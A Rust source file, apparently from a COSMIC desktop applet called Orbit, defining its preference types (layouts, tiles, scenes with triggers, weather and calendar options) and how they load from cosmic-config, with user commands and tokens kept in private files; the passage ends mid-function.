// SPDX-License-Identifier: GPL-3.0-only

//! What the user chose, kept with cosmic-config like COSMIC's own settings,
//! and the COSMIC settings the tiles flip.

use cosmic::cosmic_config::{Config, ConfigGet, ConfigSet};

use crate::app::Tile;

#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum Layout {
    Dropdown,
    /// A panel the screen's height, at its right edge.
    Side,
    Fullscreen,
    /// `Side`, at the left edge.
    SideLeft,
}

impl Layout {
    /// A side panel's edge: 1 the right one, -1 the left; None for the rest.
    pub fn side(self) -> Option<f32> {
        match self {
            Layout::Side => Some(1.0),
            Layout::SideLeft => Some(-1.0),
            Layout::Dropdown | Layout::Fullscreen => None,
        }
    }
}

/// How the cards come in as the popup opens.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, serde::Serialize, serde::Deserialize)]
pub enum Entrance {
    /// Each rising into place, one after another.
    #[default]
    Rise,
    /// Each coming out from the panel's edge, one after another.
    Panel,
    /// Each sliding in from the side, one after another.
    Side,
    /// From the left and the right in turn.
    Zipper,
    /// From the side and below at once.
    Diagonal,
    /// Rising a column at a time; with one column, all together.
    Columns,
    /// All of them together.
    Whole,
    /// There at once; a side panel too.
    None,
}

/// What degrees, speeds and amounts are written in.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, serde::Serialize, serde::Deserialize)]
pub enum Units {
    /// As the region writes them.
    #[default]
    Auto,
    Metric,
    Imperial,
}

/// The gap between the icons on the panel.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum Spacing {
    Small,
    Medium,
    Large,
    /// As COSMIC's interface density sets it.
    Native,
}

impl Spacing {
    /// `native`: the theme's, from the interface density.
    pub fn gap(self, native: u16) -> u16 {
        match self {
            Spacing::Native => native,
            Spacing::Small => 2,
            Spacing::Medium => 6,
            Spacing::Large => 12,
        }
    }
}

/// A tile of the user's own: a command to run, and optionally one whose
/// success means "on". Both run through `sh -c`, on the host.
#[derive(Debug, Clone, PartialEq, Default, serde::Serialize, serde::Deserialize)]
#[serde(default)]
pub struct Custom {
    pub id: u32,
    pub name: String,
    pub command: String,
    /// An icon name; empty: a generic one.
    pub icon: String,
    /// Exit 0: the tile is lit. Empty: a plain launcher.
    pub status: String,
    /// Ask before running (log out, power off…).
    pub confirm: bool,
}

/// The icons a scene can have; the first when none is picked.
pub const SCENE_ICONS: [&str; 8] = [
    "starred-symbolic",
    "camera-video-symbolic",
    "weather-clear-night-symbolic",
    "weather-clear-symbolic",
    "image-red-eye-symbolic",
    "audio-headphones-symbolic",
    "applications-games-symbolic",
    "user-home-symbolic",
];

/// Several settings at one click. Each None is left as it is.
#[derive(Debug, Clone, PartialEq, Default, serde::Serialize, serde::Deserialize)]
#[serde(default)]
pub struct Scene {
    pub id: u32,
    pub name: String,
    /// An icon name; empty: a generic one.
    pub icon: String,
    pub dnd: Option<bool>,
    pub dark: Option<bool>,
    /// 0..1, as the sliders.
    pub volume: Option<f32>,
    pub mic_muted: Option<bool>,
    pub brightness: Option<f32>,
    /// External monitor DDC brightness (0..1).
    pub ddc_brightness: Option<f32>,
    /// A power profile: "power-saver", "balanced", "performance".
    pub power: Option<String>,
    pub game_mode: Option<bool>,
    pub keep_awake: Option<bool>,
    pub airplane: Option<bool>,
    /// The sound output to make the default one, by a part of its name.
    pub audio_sink: Option<String>,
    /// A command run (`sh -c`, on the host) as the scene is set. Kept
    /// privately, as the tiles' are: see `Prefs::custom`, `OwnCommands`.
    pub command: Option<String>,
    /// Named desktop widget stack profile to activate.
    pub widget_profile: Option<String>,
    /// Home Assistant scene/entity to trigger (e.g. "scene.focus" or "light.desk").
    pub ha_entity: Option<String>,
    /// What switches it on by itself; none: only a click.
    pub triggers: Vec<Trigger>,
}

/// What switches a scene on by itself, at the moment it comes.
#[derive(Debug, Clone, PartialEq, Eq, Hash, serde::Serialize, serde::Deserialize)]
pub enum Trigger {
    /// Each day at this local time.
    At { hour: u8, minute: u8 },
    /// An app starts using the camera.
    CameraOn,
    /// The last app stops using the camera.
    CameraOff,
    /// A timed calendar event starts.
    MeetingStarts,
    /// A timed calendar event ends.
    MeetingEnds,
    /// The battery drops below this percent while discharging.
    BatteryBelow(u8),
    /// The charger is plugged in.
    PluggedIn,
    /// The charger is unplugged.
    Unplugged,
    /// Connected to a Wi-Fi network with this name (SSID).
    WifiConnected(String),
    /// An external monitor is connected (empty string matches any monitor).
    MonitorConnected(String),
    /// An external monitor is disconnected (empty string matches any monitor).
    MonitorDisconnected(String),
    /// A Bluetooth device connects (empty string matches any device, or name substring).
    BluetoothConnected(String),
    /// An application/process starts running (name substring).
    AppRunning(String),
}

impl Scene {
    /// Whether `now` (the same fields, None where unknown) already is as
    /// this scene sets it. Levels within a few percent: the sliders and
    /// wpctl round. Never for a scene that only does things (runs a
    /// command, picks an output, a profile): there's no state to be in.
    pub fn matches(&self, now: &Scene) -> bool {
        fn same<T: PartialEq>(want: &Option<T>, now: &Option<T>) -> bool {
            want.is_none() || want == now
        }
        fn near(want: Option<f32>, now: Option<f32>) -> bool {
            want.is_none_or(|w| now.is_some_and(|n| (w - n).abs() <= 0.03 + f32::EPSILON))
        }
        let states = self.dnd.is_some()
            || self.dark.is_some()
            || self.volume.is_some()
            || self.mic_muted.is_some()
            || self.brightness.is_some()
            || self.power.is_some()
            || self.game_mode.is_some()
            || self.keep_awake.is_some()
            || self.airplane.is_some();
        states
            && same(&self.dnd, &now.dnd)
            && same(&self.dark, &now.dark)
            && near(self.volume, now.volume)
            && same(&self.mic_muted, &now.mic_muted)
            && near(self.brightness, now.brightness)
            && same(&self.power, &now.power)
            && same(&self.game_mode, &now.game_mode)
            && same(&self.keep_awake, &now.keep_awake)
            && same(&self.airplane, &now.airplane)
    }
}

/// A card of the user's own: what a command prints (see `crate::script`),
/// read again every `interval_secs` while the popup is open.
#[derive(Debug, Clone, PartialEq, serde::Serialize, serde::Deserialize)]
#[serde(default)]
pub struct ScriptCard {
    pub id: u32,
    pub name: String,
    pub command: String,
    pub interval_secs: u32,
}

impl Default for ScriptCard {
    fn default() -> Self {
        Self { id: 0, name: String::new(), command: String::new(), interval_secs: 60 }
    }
}

impl ScriptCard {
    /// Not more often than every five seconds.
    pub fn every(&self) -> std::time::Duration {
        std::time::Duration::from_secs(self.interval_secs.max(5).into())
    }
}

/// How strongly a tile shows that it's on.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum TileStyle {
    /// The whole tile in the accent.
    High,
    /// Only its icon, on a square of the accent.
    Medium,
    /// Never lit: its text tells.
    Low,
}

/// How long a dropped Wi-Fi is marked on the panel.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum WifiBadge {
    Off,
    HalfMinute,
    Minute,
    FiveMinutes,
    /// Until it's back.
    Back,
}

impl WifiBadge {
    pub fn lasts(self) -> Option<std::time::Duration> {
        let secs = match self {
            WifiBadge::Off => 0,
            WifiBadge::HalfMinute => 30,
            WifiBadge::Minute => 60,
            WifiBadge::FiveMinutes => 300,
            WifiBadge::Back => return None,
        };
        Some(std::time::Duration::from_secs(secs))
    }
}

/// Which tiles show their icon on the panel.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum PanelIcons {
    None,
    Active,
    All,
}

/// How the forecast's hours show: in columns, as clock-weather-card's
/// strip, or as one bar colored by the weather, as lovelace-hourly-weather's.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum HourStyle {
    Strip,
    Bar,
}

/// A forecast's figure besides the temperature, or in its place.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum Measure {
    Off,
    Temperature,
    /// Chance of rain or snow.
    Chance,
    /// How much rain or snow.
    Amount,
    Wind,
    Humidity,
    Uv,
}

/// Where a card's moving picture goes: the weather's sky, the calendar's
/// month (while the cards move after opening).
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum Scenery {
    Off,
    /// Behind its head only, open or not.
    Head,
    /// Behind the whole card when it's open.
    Card,
}

/// What the weather's bar says in each stretch of one weather.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum BarLabel {
    Off,
    Name,
    Icon,
}

/// The forecast's colors: the COSMIC theme's, the cards' own (clock-weather-
/// card's and lovelace-hourly-weather's), or the theme's accent.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum Palette {
    Theme,
    Colorful,
    Accent,
}

/// What the weather's line says besides the place.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum Detail {
    FeelsLike,
    Wind,
    Humidity,
    Uv,
    /// Today's sunrise and sunset.
    Sun,
}

impl Detail {
    pub const ALL: [Detail; 5] = [Detail::FeelsLike, Detail::Wind, Detail::Humidity, Detail::Uv, Detail::Sun];
}

/// A part of the popup, shown or not, in an order of the user's.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, serde::Serialize, serde::Deserialize)]
pub enum Section {
    Status,
    Controls,
    Calendar,
    Weather,
    Notifications,
    Island,
    /// Sound on a card of its own: levels, devices, apps.
    Audio,
    /// Processor, memory and network use.
    System,
    /// The open to-dos.
    Tasks,
    /// Other places' time, and timers.
    Clocks,
    /// A note that stays.
    Notes,
    /// Docker's Compose stacks and containers.
    Docker,
    /// systemd's services.
    Services,
    /// The AI coding assistants' usage limits.
    Usage,
    /// SSH hosts to connect to.
    Ssh,
    /// The ports something listens on.
    Ports,
    /// libvirt's virtual machines.
    Vms,
    /// Phones paired with KDE Connect.
    Phone,
    /// Tailscale VPN status and peers.
    Tailscale,
    /// Local clipboard history.
    Clipboard,
    /// Local Git repositories status.
    Git,
    /// Server & endpoint uptime/ping monitor.
    Uptime,
    /// Local backup & snapshot status.
    Backups,
    /// Local Home Assistant entities.
    HomeAssistant,
    /// Daily habit tracker.
    Habits,
    /// Currently open desktop windows with live thumbnails.
    Windows,
    /// Recently used and recently created files inside the user's home folders.
    RecentFiles,
    /// The user's own, by its id (see `ScriptCard`).
    Script(u32),
}

impl Section {
    pub const ALL: [Section; 27] = [
        Section::Status,
        Section::Controls,
        Section::Calendar,
        Section::Weather,
        Section::Notifications,
        Section::Island,
        Section::Audio,
        Section::System,
        Section::Tasks,
        Section::Clocks,
        Section::Notes,
        Section::Docker,
        Section::Services,
        Section::Usage,
        Section::Ssh,
        Section::Ports,
        Section::Vms,
        Section::Phone,
        Section::Tailscale,
        Section::Clipboard,
        Section::Git,
        Section::Uptime,
        Section::Backups,
        Section::HomeAssistant,
        Section::Habits,
        Section::Windows,
        Section::RecentFiles,
    ];

    /// Whether this card contributes optional mini-infos/indicators to the panel bar button.
    pub const fn has_panel_info(self) -> bool {
        matches!(
            self,
            Section::Notifications
                | Section::Calendar
                | Section::Controls
                | Section::System
                | Section::Usage
                | Section::Weather
                | Section::Clocks
                | Section::Status
        )
    }
}

#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
#[serde(default)]
pub struct Prefs {
    /// Shown tiles, in order; the rest are hidden.
    pub tiles: Vec<Tile>,
    pub layout: Layout,
    pub clock: bool,
    /// Tiles shown as only their icon, a quarter wide.
    pub small: Vec<Tile>,
    pub panel_icons: PanelIcons,
    /// The calendar's month open, or only today's line.
    pub calendar_open: bool,
    /// Each part of the popup on its own, or all on one surface.
    pub islands: bool,
    pub spacing: Spacing,
    /// More space between the panel's groups of icons: what's come up, the
    /// system's state, the readouts and the clock.
    pub group_icons: bool,
    /// The sound page's per-app volumes open.
    pub mixer_open: bool,
    /// The pomodoro's time left on the panel while it runs.
    pub pomodoro_panel: bool,
    /// A connected Bluetooth headset's charge on the panel.
    pub bt_battery_panel: bool,
    /// The battery on the panel red when low and not charging.
    pub low_battery_badge: bool,
    /// A notification when the battery has charged to its limit (or full).
    pub charge_alert: bool,
    /// How long the panel shows that Wi-Fi dropped.
    pub wifi_badge: WifiBadge,
    /// Tiles of the user's own, each running a command. Not with the rest:
    /// COSMIC's config folder is shared with other Flatpaks that could put
    /// commands here for Orbit to run on the host. See `custom_path`.
    #[serde(skip)]
    pub custom: Vec<Custom>,
    pub tile_style: TileStyle,
    /// Services kept in view on the card: "system:nginx.service",
    /// "user:syncthing.service".
    pub pinned_services: Vec<String>,
    /// Places connected to with SSH lately, the latest first. Kept apart
    /// (see `custom`): COSMIC's config folder is shared with other Flatpaks.
    #[serde(skip)]
    pub recent_ssh: Vec<String>,
    /// Cards of the user's own, each a command. Kept apart (see `custom`).
    #[serde(skip)]
    pub scripts: Vec<ScriptCard>,
    /// Do not disturb while a pomodoro focus runs.
    pub focus_dnd: bool,
    /// Shown parts of the popup, in order; the rest are hidden.
    pub sections: Vec<Section>,
    /// The weather's place; none: the time zone's city.
    pub weather_place: Option<crate::weather::Place>,
    /// More places, at most four, a swipe away on the card.
    pub weather_places: Vec<crate::weather::Place>,
    /// The weather now on the panel.
    pub weather_panel: bool,
    /// The AI assistants' usage meter on the panel, when signed in to one.
    pub usage_panel: bool,
    /// The forecast open, or only today's line.
    pub weather_open: bool,
    /// The forecast's hours shown, and how many (up to 48).
    pub weather_hourly: bool,
    pub weather_scenery: Scenery,
    pub calendar_scenery: Scenery,
    /// Calendars (their EDS uids) Orbit doesn't show.
    pub hidden_calendars: Vec<String>,
    /// The calendar open on the week ahead's events, not the month.
    pub calendar_agenda: bool,
    /// Beside today's date: the day of the year ("336/365") over its bar.
    pub calendar_year_day: bool,
    /// Beside today's date: the week of the year ("Week 49").
    pub calendar_week: bool,
    /// Each row of the month with its week's number before it.
    pub calendar_week_column: bool,
    /// The AI usage card's bars: what's left of a window, not what's used.
    pub usage_left: bool,
    /// A mark on those bars: how far the window's time has run.
    pub usage_pace: bool,
    /// Assistants (their names) the usage card and panel leave out.
    pub usage_hidden: Vec<String>,
    /// The usage card's bars two to a line: the session beside the week.
    pub usage_pairs: bool,
    /// When a window used faster than its time passes would run out.
    pub usage_forecast: bool,
    /// Under each assistant's bars, its last 24 hours as a curve.
    pub usage_history: bool,
    /// On the panel, only the assistant nearest a limit.
    pub usage_panel_fullest: bool,
    /// A notification as a limit is nearly used up, and as it starts over.
    pub usage_alerts: bool,
    /// Saturdays and Sundays in a color of their own in the month.
    pub calendar_weekends: bool,
    /// The days of the holiday calendars' events in that color too.
    pub calendar_holidays: bool,
    /// The event the calendar counts the days down to.
    pub countdown: Option<crate::calendar::Countdown>,
    /// The week's first day (0 Monday … 6 Sunday); none: the region's.
    pub week_start: Option<u8>,
    /// Days the agenda looks ahead, today with them.
    pub agenda_days: u8,
    /// The panel's clock: with the date, the day of the week, the seconds,
    /// the week of the year.
    pub clock_date: bool,
    pub clock_weekday: bool,
    pub clock_seconds: bool,
    pub clock_week: bool,
    /// The clock in the middle of the panel's button, the icons on one side
    /// and the readouts on the other, the shorter side padded.
    pub clock_middle: bool,
    /// On the panel: the network's speed down and up.
    pub net_panel: bool,
    /// On the panel: the time the battery has left, beside its icon.
    pub battery_time_panel: bool,
    /// A second time zone after the panel's clock (one of `clocks`).
    pub clock_zone: Option<String>,
    pub units: Units,
    /// The wind in metres a second (with metric units).
    pub wind_ms: bool,
    /// With `animate`: only what answers a press or an opening moves, for
    /// a moment; nothing drifts after (the sky, the month's picture).
    pub calm: bool,
    /// How the cards come in, with `animate`.
    pub entrance: Entrance,
    /// The cards go a little past their place as they come in, then settle.
    pub spring: bool,
    /// The cards stay open or folded as they were left; off: all start folded.
    pub remember_open: bool,
    /// Less room between the cards and in them.
    pub dense: bool,
    /// The version that last ran: a newer one says what's new, once.
    pub seen_version: String,
    pub weather_hours: u8,
    pub weather_style: HourStyle,
    /// Under each hour, or each label of the bar.
    pub weather_hour_measure: Measure,
    /// The strip's sunrise and sunset, between the hours.
    pub weather_sun: bool,
    pub weather_bar_label: BarLabel,
    /// The bar's hours per label under it.
    pub weather_label_every: u8,
    pub weather_bar_temperatures: bool,
    /// Days in the forecast, today with them (up to 7).
    pub weather_days: u8,
    /// What the days' bars show.
    pub weather_day_measure: Measure,
    pub weather_palette: Palette,
    /// A dot on today's bar at the temperature now.
    pub weather_now_dot: bool,
    /// Temperatures to a tenth of a degree.
    pub weather_decimals: bool,
    pub weather_details: Vec<Detail>,
    /// Rain about to start, hail and ice ahead, as notifications.
    pub weather_alerts: bool,
    /// The air quality and today's pollen, on the open weather card.
    pub weather_air: bool,
    pub weather_pollen: bool,
    /// Pollen at or over the level today, as a notification.
    pub pollen_alerts: bool,
    pub pollen_alert_level: crate::air::Level,
    /// The cards moving for a while after the popup opens: the weather's
    /// icons and backdrop, bars growing in, what marks now glowing.
    pub animate: bool,
    /// A soft click on a tile, a chime when a timer or pomodoro phase ends.
    pub sounds: bool,
    /// The notifications' list open, or only their count.
    pub notifications_open: bool,
    /// Other places' clocks, by time zone ("America/New_York").
    pub clocks: Vec<String>,
    /// Columns the popup's parts sit in, 1 to 3; none: two in fullscreen,
    /// one otherwise.
    pub columns: Option<u8>,
    /// Width of each column (1..=5 items per row; 2 = current normal width).
    pub column_slots: [u8; 3],
    /// Parts put in another column than their own.
    pub placement: Vec<(Section, u8)>,
    /// Parts always in view; the others wait under "More", out of sight
    /// till it's opened (notifications rise above it while there's a new
    /// one). In one column only: with more, there's room for all.
    pub pinned: Vec<Section>,
    /// What's under "More" shown.
    pub more_open: bool,
    /// The cards not pinned wait under "More". Off, as it was: all in view.
    pub compact: bool,
    /// Today's next meeting on the panel, from `meeting_ahead` minutes before.
    pub meeting_panel: bool,
    /// A notification as a meeting starts.
    pub meeting_notify: bool,
    pub meeting_ahead: u8,
    /// Apps whose notifications Orbit neither keeps nor counts, by name.
    pub muted_apps: Vec<String>,
    /// Tiles setting several things at once.
    pub scenes: Vec<Scene>,
    /// Pomodoro lengths (in minutes).
    pub pomodoro_focus: u16,
    pub pomodoro_break: u16,
    pub pomodoro_long_break: u16,
    /// Dynamic auto-height widget stacks placed freely on the desktop.
    pub desktop_stacks: Vec<DesktopStack>,
    /// Pinned cards that remain visible in the click-to-open popup as well.
    pub desktop_popup_also: Vec<Section>,
    /// Spacing between cards inside a stack and minimum inset from screen edges.
    pub desktop_gap: u16,
    /// Default overlap/z-order layer for desktop widget stacks.
    pub desktop_layer: WidgetLayer,
    /// When true, newly pinned / Desktop-only cards hide their panel bar mini-infos by default.
    pub desktop_hide_panel_info: bool,
    /// Pinned cards whose panel bar mini-infos should be hidden while Desktop-only.
    pub desktop_panel_hidden: Vec<Section>,
    /// Named desktop widget layout profiles (e.g., "Work", "Home").
    pub widget_profiles: Vec<WidgetProfile>,
    /// Maximum unpinned clipboard history items kept.
    pub clipboard_limit: u16,
    /// Directories scanned for local Git repositories.
    pub git_roots: Vec<String>,
    /// Endpoints checked by the Uptime / Ping card.
    pub uptime_endpoints: Vec<crate::uptime::Endpoint>,
    /// Days after which a backup source is flagged as stale.
    pub backup_warn_days: u16,
    /// The user's own command telling the backups' state, run (`sh -c`, on
    /// the host) as the card is read. Kept privately, as the tiles' are:
    /// see `custom`, `OwnCommands`.
    pub backup_custom_cmd: String,
    /// Local Home Assistant base URL (e.g. "http://homeassistant.local:8123"),
    /// and its Long-Lived Access Token. Both kept privately (0600 files) and
    /// never exported: the token is sent to whatever the address says, so
    /// neither is another program's (or a settings file's) to set.
    #[serde(skip)]
    pub ha_url: String,
    #[serde(skip)]
    pub ha_token: String,
    /// Home Assistant entity IDs to show (empty: auto-pick top lights/switches/sensors).
    pub ha_entities: Vec<String>,
    /// 20-20-20 eye-care break reminder every 20 minutes.
    pub eye_care: bool,
    /// User-saved popup card layouts (never holds personal card data or desktop stacks).
    pub popup_layouts: Vec<crate::profiles::PopupLayout>,
    /// Per-card settings for the opt-in Recent Files card.
    pub recent_files: crate::recent_files::RecentFilesPrefs,
    /// Whether the Recent Files card is unfolded in the popup/widgets.
    pub recent_files_open: bool,
}

/// A saved desktop widget layout profile.
#[derive(Debug, Clone, PartialEq, Eq, Default, serde::Serialize, serde::Deserialize)]
#[serde(default)]
pub struct WidgetProfile {
    pub name: String,
    pub stacks: Vec<DesktopStack>,
}

/// Which Wayland layer-shell plane a desktop widget stack sits on.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, serde::Serialize, serde::Deserialize)]
pub enum WidgetLayer {
    /// Only on the desktop background, behind all normal windows.
    #[default]
    Bottom,
    /// Above normal windows (alongside panels), below fullscreen apps.
    Top,
    /// Above everything, including fullscreen applications.
    Overlay,
}

/// A freely-placed vertical stack of dynamic-height cards on the desktop.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(default)]
pub struct DesktopStack {
    pub id: u32,
    pub x: i32,
    pub y: i32,
    pub width: u32,
    pub cards: Vec<Section>,
    /// None: inherit `Prefs::desktop_layer`.
    pub layer: Option<WidgetLayer>,
    /// Ignore pointer input when on Top/Overlay so clicks pass through to windows underneath.
    pub click_through: bool,
    /// Target Wayland output connector name (e.g. "DP-3", "HDMI-A-1"); None follows active/default output.
    pub output: Option<String>,
}

impl Default for DesktopStack {
    fn default() -> Self {
        Self {
            id: 1,
            x: 8,
            y: 8,
            width: 380,
            cards: Vec::new(),
            layer: None,
            click_through: false,
            output: None,
        }
    }
}

impl Default for Prefs {
    fn default() -> Self {
        Self {
            tiles: Tile::DEFAULT.to_vec(),
            layout: Layout::Dropdown,
            clock: true,
            small: Vec::new(),
            panel_icons: PanelIcons::Active,
            calendar_open: false,
            islands: false,
            spacing: Spacing::Medium,
            group_icons: false,
            mixer_open: false,
            pomodoro_panel: true,
            bt_battery_panel: true,
            low_battery_badge: true,
            charge_alert: false,
            wifi_badge: WifiBadge::Off,
            custom: Vec::new(),
            tile_style: TileStyle::High,
            focus_dnd: false,
            pinned_services: Vec::new(),
            recent_ssh: Vec::new(),
            scripts: Vec::new(),
            // The cards added later start off, there to turn on.
            sections: Section::ALL
                .into_iter()
                .filter(|s| !matches!(s, Section::Audio | Section::System | Section::Tasks | Section::Clocks | Section::Notes | Section::Docker | Section::Services | Section::Usage | Section::Ssh | Section::Ports | Section::Vms | Section::Phone | Section::Tailscale | Section::Clipboard | Section::Git | Section::Uptime | Section::Backups | Section::HomeAssistant | Section::Habits | Section::Windows | Section::RecentFiles))
                .collect(),
            weather_place: None,
            weather_places: Vec::new(),
            weather_panel: false,
            usage_panel: true,
            weather_open: false,
            weather_hourly: true,
            weather_scenery: Scenery::Card,
            calendar_scenery: Scenery::Card,
            hidden_calendars: Vec::new(),
            calendar_agenda: false,
            calendar_year_day: true,
            calendar_week: false,
            calendar_week_column: false,
            usage_left: false,
            usage_pace: true,
            usage_hidden: Vec::new(),
            usage_pairs: true,
            usage_forecast: true,
            usage_history: false,
            usage_panel_fullest: false,
            usage_alerts: false,
            calendar_weekends: false,
            calendar_holidays: true,
            countdown: None,
            week_start: None,
            agenda_days: 7,
            clock_date: true,
            clock_weekday: false,
            clock_seconds: false,
            clock_week: false,
            clock_middle: false,
            net_panel: false,
            battery_time_panel: false,
            clock_zone: None,
            units: Units::Auto,
            wind_ms: false,
            calm: false,
            entrance: Entrance::Rise,
            spring: false,
            remember_open: true,
            dense: false,
            seen_version: String::new(),
            weather_hours: 24,
            weather_style: HourStyle::Bar,
            weather_hour_measure: Measure::Chance,
            weather_sun: true,
            weather_bar_label: BarLabel::Icon,
            weather_label_every: 3,
            weather_bar_temperatures: true,
            weather_days: 5,
            weather_day_measure: Measure::Temperature,
            weather_palette: Palette::Theme,
            weather_now_dot: true,
            weather_decimals: false,
            weather_details: vec![Detail::FeelsLike, Detail::Wind],
            weather_alerts: true,
            weather_air: true,
            weather_pollen: true,
            pollen_alerts: false,
            pollen_alert_level: crate::air::Level::High,
            animate: true,
            sounds: false,
            notifications_open: true,
            columns: None,
            // Two items to a row: the usual 380 px.
            column_slots: [2, 2, 2],
            clocks: Vec::new(),
            placement: Vec::new(),
            pinned: vec![Section::Status, Section::Controls, Section::Island],
            more_open: false,
            compact: false,
            meeting_panel: true,
            meeting_notify: true,
            meeting_ahead: 10,
            muted_apps: Vec::new(),
            scenes: Vec::new(),
            pomodoro_focus: 25,
            pomodoro_break: 5,
            pomodoro_long_break: 15,
            desktop_stacks: Vec::new(),
            desktop_popup_also: Vec::new(),
            desktop_gap: 8,
            desktop_layer: WidgetLayer::Bottom,
            desktop_hide_panel_info: false,
            desktop_panel_hidden: Vec::new(),
            widget_profiles: Vec::new(),
            clipboard_limit: 30,
            git_roots: vec![GIT_ROOT.into()],
            uptime_endpoints: Vec::new(),
            backup_warn_days: 7,
            backup_custom_cmd: String::new(),
            ha_url: String::new(),
            ha_token: String::new(),
            ha_entities: Vec::new(),
            eye_care: false,
            popup_layouts: Vec::new(),
            recent_files: crate::recent_files::RecentFilesPrefs::default(),
            recent_files_open: true,
        }
    }
}

/// What the version saved as seen last says of the one running now.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Seen {
    /// Nothing saved: a fresh install, with nothing new to tell.
    Fresh,
    Updated,
    Same,
}

impl Seen {
    pub fn of(saved: &str, running: &str) -> Seen {
        match saved {
            "" => Seen::Fresh,
            saved if saved == running => Seen::Same,
            _ => Seen::Updated,
        }
    }
}

fn config() -> Option<Config> {
    // A test's settings are the defaults: the user's are neither read nor written.
    if cfg!(test) {
        return None;
    }
    Config::new(crate::APP_ID, 1).ok()
}

/// A preview (`ORBIT_PREVIEW`) shows nothing of the user's and saves
/// nothing, and so does every test.
pub fn previewing() -> bool {
    cfg!(test) || std::env::var_os("ORBIT_PREVIEW").is_some()
}

impl Prefs {
    pub fn load() -> Self {
        let mut prefs = Self::load_shared();
        load_private(&mut prefs);
        prefs.recent_ssh = match private("recent-ssh.json").and_then(|path| std::fs::read(path).ok()) {
            Some(bytes) => serde_json::from_slice(&bytes).unwrap_or_default(),
            None => {
                // 1.0.0 kept them in the shared settings: moved here, and
                // cleared there by saving those without them.
                let old = old_recent_ssh();
                if !old.is_empty() {
                    save_recent_ssh(&old);
                    prefs.save();
                }
                old
            }
        };
        prefs
    }

    /// What is saved in COSMIC's config, without what Orbit keeps privately.
    pub fn load_shared() -> Self {
        let Some(c) = config() else { return Self::default() };
        match c.get::<Prefs>("prefs") {
            // A command found there isn't Orbit's own (see `save`): never run.
            Ok(mut prefs) => {
                prefs.take_commands();
                return prefs;
            }
            // Saved but not readable (a newer Orbit's, a hand edit): kept
            // aside before the defaults are saved over it.
            Err(err) if err.is_err() => {
                let saved = config_home().map(|home| home.join("cosmic").join(crate::APP_ID).join("v1").join("prefs"));
                let aside = private("prefs.bad");
                if let (Some(saved), Some(aside)) = (saved, aside) {
                    tracing::warn!("your settings don't read ({err}); kept as {}", aside.display());
                    _ = std::fs::create_dir_all(aside.parent().unwrap_or(&aside));
                    _ = std::fs::copy(saved, aside);
                }
                return Self::default();
            }
            Err(_) => {}
        }
        // Kept a key each before 0.2.
        let mut prefs = Self::default();
        {
            if let Ok(v) = c.get("tiles") {
                prefs.tiles = v;
            }
            if let Ok(v) = c.get("layout") {
                prefs.layout = v;
            }
            if let Ok(false) = c.get::<bool>("calendar") {
                prefs.sections.retain(|s| *s != Section::Calendar);
            }
            if let Ok(v) = c.get("clock") {
                prefs.clock = v;
            }
            if let Ok(v) = c.get("small") {
                prefs.small = v;
            }
            if let Ok(v) = c.get("panel_icons") {
                prefs.panel_icons = v;
            }
            if let Ok(v) = c.get("calendar_open") {
                prefs.calendar_open = v;
            }
            if let Ok(v) = c.get("islands") {
                prefs.islands = v;
            }
            if let Ok(v) = c.get("spacing") {
                prefs.spacing = v;
            }
            if let Ok(v) = c.get("mixer_open") {
                prefs.mixer_open = v;
            }
            if let Ok(v) = c.get("pomodoro_panel") {
                prefs.pomodoro_panel = v;
            }
        }
        prefs
    }

    /// Whether temperatures are written in Fahrenheit (and with them
    /// miles and inches): as set, or as the region does.
    pub fn fahrenheit(&self) -> bool {
        match self.units {
            Units::Auto => crate::i18n::fahrenheit(),
            Units::Metric => false,
            Units::Imperial => true,
        }
    }

    /// Days the agenda shows, today first.
    pub fn agenda_days(&self) -> i8 {
        self.agenda_days.clamp(1, 31) as i8
    }

    pub fn columns(&self) -> usize {
        match self.columns {
            Some(n) => n.clamp(1, 3) as usize,
            None if self.layout == Layout::Fullscreen => 2,
            None => 1,
        }
    }

    /// Configured item-slots per row for `col` (1..=5; 2 = normal 380px width).
    pub fn column_slots(&self, col: usize) -> u8 {
        self.column_slots.get(col).copied().unwrap_or(2).clamp(1, 5)
    }

    /// Updates the width (in 1..=5 item-slots per row) of column `col`.
    pub fn set_column_slots(&mut self, col: usize, slots: u8) {
        if let Some(slot) = self.column_slots.get_mut(col) {
            *slot = slots.clamp(1, 5);
        }
    }

    /// The column a part sits in: the one it was put in, or its own.
    pub fn column(&self, section: Section) -> usize {
        let own = match section {
            Section::Status | Section::Controls => 0,
            Section::Calendar | Section::Weather | Section::Tasks | Section::Clocks | Section::Notes | Section::Services | Section::Ssh | Section::Phone | Section::Clipboard | Section::Habits | Section::Windows | Section::RecentFiles => 1,
            Section::Notifications | Section::Island | Section::Audio | Section::System | Section::Docker | Section::Ports | Section::Vms | Section::Usage | Section::Tailscale | Section::Git | Section::Uptime | Section::Backups | Section::HomeAssistant => 2,
            Section::Script(_) => 2,
        };
        let put = self.placement.iter().find(|(s, _)| *s == section).map(|(_, c)| *c as usize);
        put.unwrap_or(own).min(self.columns() - 1)
    }

    /// Under "More" (in one column), not always in view.
    pub fn tucked(&self, section: Section) -> bool {
        !self.pinned.contains(&section)
    }

    pub fn is_pinned(&self, section: Section) -> bool {
